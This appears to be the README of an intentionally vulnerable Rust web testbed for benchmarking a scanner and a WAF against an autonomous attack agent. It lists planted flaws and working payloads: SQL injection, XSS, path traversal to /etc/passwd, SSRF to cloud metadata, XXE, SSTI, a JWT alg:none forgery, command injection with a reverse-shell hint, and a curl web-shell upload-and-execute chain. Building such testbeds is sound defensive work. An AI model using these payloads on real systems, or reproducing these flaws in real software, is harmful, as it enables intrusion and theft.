# AST — Attack Surface Testbed

> ⚠️ **VULNERABLE TESTBED FOR REDDOG / REDGUARD — LOCAL USE ONLY** ⚠️
>
> This is a **deliberately vulnerable** web application. Every "flaw" below is
> intentional. Run it only on a local machine or in Docker bound to loopback.
> **Never** expose it to a LAN or the internet.

A small Rust (axum + SQLite) web app whose only job is to be attacked, so you can
measure two tools against the **ARTEX** autonomous attack agent:

- **RedDog** — static source/dependency scanner. Run it against this repo and
  check it finds the planted secrets, weak crypto, injection sinks and
  vulnerable dependencies (the **①** list below).
- **RedGuard** — runtime guard / WAF. Put it in front of the running app and
  check it blocks ARTEX's recon and exploitation (the **②** list below).

> RedDog / RedGuard themselves are **not** wired up here yet — that's done later,
> inside the lab. This repo is just the target app + a built-in monitor.

## Run

### Native
```bash
cargo run            # serves http://localhost:3000
# optional: PORT=8080 cargo run
```

### Docker
```bash
docker compose up --build    # http://127.0.0.1:3000
```

Open:
- **Dashboard** — <http://localhost:3000/> — every endpoint with a one-click payload.
- **Monitor** — <http://localhost:3000/monitor> — live view of every request that
  reached the app (i.e. what RedGuard did *not* block), with attack-signature
  flags and per-class counts. Auto-refreshes every 2s.
- **Raw logs** — `/test-logs` (HTML) · `/test-logs.json` (JSON) · `logs/requests.log` (file).
- **Reset** — the button on the dashboard/monitor (or `POST /reset`) re-seeds the
  DB, deletes uploaded files (web shells) and clears the log — one click between A/B runs.

Demo login: `admin / admin123` (also `alice / password1`, `bob / hunter2`).

---

## ① RedDog must find these (static / source)

| Vulnerability | Location |
|---|---|
| Hardcoded JWT secret `secret123` | `src/config.rs`, `src/routes/auth.rs` |
| Fake AWS key / Stripe token / DB password | `src/config.rs`, `.env.bak` |
| Committed `.env` backup with secrets | `.env.bak` |
| MD5 password hashing | `src/db.rs`, `src/routes/auth.rs` |
| SQL built by string concatenation | `src/routes/auth.rs`, `src/routes/search.rs` |
| OS command from user input | `src/routes/ping.rs`, `src/routes/upload.rs` |
| TLS verification disabled | `src/routes/fetch.rs` (`danger_accept_invalid_certs`) |
| Unrestricted file write / exec | `src/routes/upload.rs` |
| Vulnerable dependency (RUSTSEC) | `Cargo.toml` → `chrono 0.4.19` (pulls `time 0.1.x`): RUSTSEC-2020-0159, RUSTSEC-2020-0071 |

---

## ② RedGuard must block these when ARTEX attacks (runtime)

### Recon & web mapping
| Target | Probe |
|---|---|
| Leaky server headers | `Server`, `X-Powered-By`, `X-Debug-Build` on every response |
| robots.txt leaking paths | `GET /robots.txt` → points at `/admin-backup`, `/.env.bak` |
| Leaked env backup | `GET /.env.bak` |
| Open API docs (no auth) | `GET /api-docs` |
| Unprotected admin backup | `GET /admin-backup` (dumps secrets) |

### Web shell upload & RCE
| Attack | Payload |
|---|---|
| Unrestricted upload | `POST /upload` (multipart `file`) — no extension/MIME check, stored executable + web-served under `/uploads/` |
| Run uploaded shell (RCE) | `GET /api/run?file=shell.sh` |
| Command injection | `GET /api/ping?host=127.0.0.1;id` — also `| nc …` for reverse shell |

```bash
# web-shell chain
printf '#!/bin/sh\nid; uname -a\n' > shell.sh
curl -F 'file=@shell.sh' http://localhost:3000/upload
curl 'http://localhost:3000/api/run?file=shell.sh'
```

### Web & browser-based attacks
| Attack | Payload |
|---|---|
| SQLi (login bypass) | `POST /login` username `admin'--` |
| SQLi (UNION data theft) | `GET /search?q=x' UNION SELECT username,password,role FROM users--` |
| Reflected XSS | `GET /search?q=<script>alert(1)</script>` |
| Stored XSS | `POST /reviews` body `<script>steal()</script>` → fires for every later visitor of `/reviews` |
| Path traversal / LFI | `GET /download?file=../../../../../etc/passwd` |
| IDOR | `GET /api/users/1` → increment `id`; leaks `api_key`, `email`, `ssn` |
| SSRF | `GET /api/fetch?url=http://169.254.169.254/latest/meta-data/` or `http://localhost:3000/admin-backup` |
| XXE (file read + SSRF) | `POST /api/xml` body `<!DOCTYPE r [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]><r>&xxe;</r>` |
| SSTI → RCE | `GET /api/render?tmpl={{7*7}}` (→ 49), `{{exec('id')}}`, `{{read('/etc/passwd')}}` |
| JWT alg:none bypass | `GET /api/profile?token=<forged alg:none admin token>` → admin panel leaks secrets |
| Open redirect | `GET /go?next=https://evil.example/phish` → 302 anywhere |

---

## How to run the A/B evaluation

1. **Baseline (no RedGuard).** Start AST, let ARTEX attack it directly, then open
   `/monitor` (or read `/test-logs`) to see which payloads landed — web shell
   uploaded? SQLi dumped? LFI read `/etc/passwd`?
2. **Reset** (dashboard button / `POST /reset`).
3. **Protected (RedGuard in front).** Put RedGuard between ARTEX and AST, replay
   the same attack, and compare the monitor: how many requests were blocked, and
   which payloads still reached the app (they show up flagged in the monitor).

Because the monitor records only what *reaches the app*, the gap between run 1 and
run 2 is exactly what RedGuard caught.

## Layout
```
src/
  main.rs            app wiring, middleware, static /uploads
  config.rs          hardcoded (fake) secrets
  db.rs              sqlite schema, seed, reset (MD5 passwords)
  logger.rs          request logger + attack-signature flagging
  routes/
    pages.rs         dashboard, live monitor, log views
    meta.rs          robots / .env.bak / api-docs / admin-backup + leaky headers
    auth.rs          SQLi login, weak JWT, MD5
    search.rs        SQLi + reflected XSS
    reviews.rs       stored XSS
    upload.rs        unrestricted upload + run (RCE)
    ping.rs          command injection
    download.rs      path traversal / LFI
    users.rs         IDOR
    fetch.rs         SSRF + disabled TLS verify
    xxe.rs           XXE (external entity file read + SSRF)
    ssti.rs          SSTI (template expression eval -> RCE)
    jwt.rs           JWT alg:none signature bypass
    redirect.rs      open redirect
    reset.rs         reset environment
```
